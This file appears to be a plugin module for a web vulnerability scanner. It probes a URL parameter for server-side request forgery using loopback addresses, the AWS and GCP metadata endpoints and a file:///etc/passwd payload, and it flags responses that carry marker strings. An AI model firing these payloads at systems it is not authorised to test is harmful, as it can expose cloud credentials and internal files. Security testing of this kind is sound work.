'use strict';

module.exports = {
  id: 'ssrf-internal',
  name: 'SSRF to loopback / cloud metadata',
  category: 'Injection',
  severity: 'High',
  description: 'Points a URL-fetching parameter at loopback, IPv6 loopback, the integer form of 127.0.0.1 and the AWS metadata endpoint. A response carrying a metadata marker or a loopback banner proves the server made the request.',
  tags: ['ssrf', 'metadata', 'cloud'],
  params: [
    { name: 'path', label: 'Endpoint path', default: '/ssrf', placeholder: '/fetch' },
    { name: 'param', label: 'Parameter', default: 'url', placeholder: 'url' },
  ],
  async run(ctx) {
    const path = String(ctx.params.path || '/ssrf');
    const param = String(ctx.params.param || 'url');
    const payloads = [
      { label: 'IPv4 loopback', value: 'http://127.0.0.1/', re: /LOOPBACK-REACHED|localhost|127\.0\.0\.1/i },
      { label: 'IPv6 loopback', value: 'http://[::1]/', re: /LOOPBACK-REACHED|::1/i },
      { label: 'integer loopback', value: 'http://2130706433/', re: /LOOPBACK-REACHED|integer form/i },
      { label: 'AWS metadata', value: 'http://169.254.169.254/latest/meta-data/', re: /ami-id|instance-id|iam\//i },
      { label: 'GCP metadata', value: 'http://metadata.google.internal/computeMetadata/v1/', re: /project-id|lab-project|computeMetadata/i },
      { label: 'file scheme', value: 'file:///etc/passwd', re: /root:x:0:0:/ },
    ];
    for (const test of payloads) {
      const url = `${path}${path.includes('?') ? '&' : '?'}${encodeURIComponent(param)}=${encodeURIComponent(test.value)}`;
      const res = await ctx.http(url);
      if (!res.ok) { ctx.log(`${test.label}: ${res.error}`); continue; }
      const hit = test.re.test(String(res.body || ''));
      ctx.log(`${test.label} → ${res.status} reached=${hit}`);
      if (!hit) continue;
      ctx.finding({
        severity: 'High',
        title: `SSRF: ${test.label} reached via "${param}"`,
        endpoint: res.url,
        param,
        payload: test.value,
        confidence: 'confirmed',
        evidence: { target: test.value, status: res.status, sample: String(res.body).slice(0, 500) },
      });
      return;
    }
  },
};
